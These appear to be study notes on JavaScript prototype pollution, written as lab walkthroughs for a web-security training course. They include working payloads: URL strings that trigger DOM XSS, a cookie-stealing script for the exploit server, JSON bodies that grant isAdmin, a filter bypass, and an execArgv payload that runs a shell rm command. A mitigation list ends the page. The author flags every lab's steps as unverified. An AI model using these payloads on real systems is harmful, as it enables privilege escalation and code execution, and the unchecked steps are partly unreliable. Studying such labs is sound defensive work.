[Home](../README.md) / [All topics](README.md) / Browser attacks

# Prototype pollution

> **In plain words:** One changed template affects every object in a JavaScript program.

Every JavaScript object has a family. Whisper something to the great-grandparent, and the whole family believes it. Whisper "isAdmin is true", and suddenly everyone is an admin.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [Key terms](#key-terms) · [Pollution sources](#pollution-sources) · [Pollution sinks](#pollution-sinks) · [Pollution gadgets](#pollution-gadgets) · [Labs: in the browser](#labs-in-the-browser) · [Labs: on the server](#labs-on-the-server) · [Mitigation](#mitigation)

<details>
<summary><b>Jump to a lab (9)</b></summary>

1. [DOM XSS via prototype pollution](#lab-dom-xss-via-prototype-pollution)
2. [Alternative pollution vector](#lab-alternative-pollution-vector)
3. [Flawed sanitization](#lab-flawed-sanitization)
4. [Pollution via browser APIs](#lab-pollution-via-browser-apis)
5. [Pollution in third-party libraries](#lab-pollution-in-third-party-libraries)
6. [Privilege escalation](#lab-privilege-escalation)
7. [Detecting pollution when nothing is reflected](#lab-detecting-pollution-when-nothing-is-reflected)
8. [Bypassing flawed input filters](#lab-bypassing-flawed-input-filters)
9. [Remote code execution](#lab-remote-code-execution)

</details>

## What it is

JavaScript objects inherit properties from a shared prototype. If an attacker can add a property to it, other objects receive that property too.

## Impact

- **In the browser:** usually DOM XSS, with everything that follows from it.
- **On the server:** admin rights, changed behaviour, denial of service or code execution.
- One change affects every object, so it can also break the site for everybody. Test carefully.

## Key terms

| Term | Meaning | Example |
|---|---|---|
| Object | A set of key and value pairs | `{username: "wiener"}` |
| Method | A function that belongs to an object | `user.login()` |
| Source | Where input from an outside party enters | `document.cookie` |
| Sink | A function that can run or display it | `eval()`, or `alert()` in tests |
| Gadget | Existing code that passes the property to a sink | `alert(obj.message)` |

## Pollution sources

### a. Through the URL

```text
https://vulnerable-website.com/?__proto__[evilProperty]=payload
```

Unsafe merging code then does this, which affects all objects:

```javascript
targetObject.__proto__.evilProperty = 'payload';
```

### b. Through JSON

`JSON.parse()` treats `__proto__` as an ordinary key, so it stays in the object:

```javascript
const objectLiteral = {__proto__: {evilProperty: 'payload'}};
const objectFromJson = JSON.parse('{"__proto__": {"evilProperty": "payload"}}');

objectLiteral.hasOwnProperty('__proto__');   // false
objectFromJson.hasOwnProperty('__proto__');  // true
```

When the app later merges that object, the prototype can be changed. An example that aims for admin rights:

```json
{"__proto__": {"admin": true}}
```

## Pollution sinks

A sink is a JavaScript function or page element that runs scripts or system commands and can be reached through the polluted property.

## Pollution gadgets

A gadget is existing code that reads a property nobody set. If you set it on the prototype, that code uses your value. The labs below show several.

## Labs: in the browser

**DOM Invader**, in Burp's browser, can find sources and gadgets for you. Turn on its prototype pollution option.

### Lab: DOM XSS via prototype pollution

**Goal:** Show an alert.

**Method:** A script loads a file from `config.transport_url`, which is never set. We set it on the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Open `/?__proto__[foo]=bar`. In the console, `Object.prototype` now contains `foo`.
2. Read `searchLogger.js` and find `transport_url`.
3. Open:

```text
/?__proto__[transport_url]=data:,alert(1);
```

### Lab: Alternative pollution vector

**Goal:** Show an alert.

**Method:** The brackets don't work here, but a dot does. The gadget is `sequence`, which goes into `eval()`.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Open `/?__proto__.foo=bar` and check `Object.prototype`.
2. Find `manager.sequence` in the script. The code adds `1` to it, which would break your payload.
3. End with a minus sign to keep it valid:

```text
/?__proto__.sequence=alert(1)-
```

### Lab: Flawed sanitization

**Goal:** Show an alert.

**Method:** The site removes `__proto__`, but only once. Hide one inside another.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. See that the normal payload is removed.
2. Open:

```text
/?__pro__proto__to__[transport_url]=data:,alert(1);
```

### Lab: Pollution via browser APIs

**Goal:** Show an alert.

**Method:** The developer protected `transport_url` with `Object.defineProperty()` but forgot its `value`. The browser looks for it on the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Find `Object.defineProperty` in `searchLoggerConfigurable.js`. No `value` is given.
2. Open:

```text
/?__proto__[value]=data:,alert(1);
```

### Lab: Pollution in third-party libraries

**Goal:** Show the victim's cookie.

**Method:** The gadget is hidden in a library, so let DOM Invader find it. It is `hitCallback`.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Turn on prototype pollution in DOM Invader and reload the page. It finds a source in the URL hash.
2. Click **Scan for gadgets**, then **Exploit** to confirm.
3. Put this on the exploit server and deliver it:

```html
<script>
location="https://YOUR-LAB-ID.web-security-academy.net/#__proto__[hitCallback]=alert%28document.cookie%29"
</script>
```

## Labs: on the server

These labs use the address form on **My account**, which sends JSON. If you break the server, use the lab's **Restart node application** button.

### Lab: Privilege escalation

**Goal:** Become an admin and delete `carlos`.

**Method:** The reply shows `isAdmin: false`. Set it for everybody through the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Update your address and send the request to Repeater.
2. Add this to the JSON:

```json
"__proto__": {
  "isAdmin": true
}
```

3. The reply now says `isAdmin: true`.
4. Refresh the page, open the admin panel and delete `carlos`.

### Lab: Detecting pollution when nothing is reflected

**Goal:** Prove the pollution without damaging the site.

**Method:** Change something harmless, such as the status code used for errors.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Send broken JSON, for example with a missing comma. Note the error's `status`.
2. Repair it and add:

```json
"__proto__": {
  "status": 555
}
```

3. Break the JSON again. The error now says `555`.

### Lab: Bypassing flawed input filters

**Goal:** Become an admin and delete `carlos`.

**Method:** `__proto__` is filtered, but `constructor.prototype` leads to the same place.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Confirm that the `__proto__` version changes nothing.
2. Add this instead:

```json
"constructor": {
  "prototype": {
    "isAdmin": true
  }
}
```

3. Refresh the page, open the admin panel and delete `carlos`.

### Lab: Remote code execution

**Goal:** Delete `/home/carlos/morale.txt`.

**Method:** The admin's maintenance jobs start new Node processes. `execArgv` adds options to them, including code to run.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. In the address request, add:

```json
"__proto__": {
  "execArgv": [
    "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
  ]
}
```

2. Open the admin panel and click **Run maintenance jobs**.

## Mitigation

- Block the keys `__proto__`, `constructor` and `prototype` when merging objects. A list of allowed keys is even better.
- Create objects without a prototype: `Object.create(null)`.
- Use `Map` and `Set` for data that comes from users.
- Freeze the prototype with `Object.freeze(Object.prototype)` after testing.
- Keep libraries updated.

---

Previous: [Cross-origin resource sharing (CORS)](25-cors.md) | Next: [WebSocket vulnerabilities](27-websockets.md)
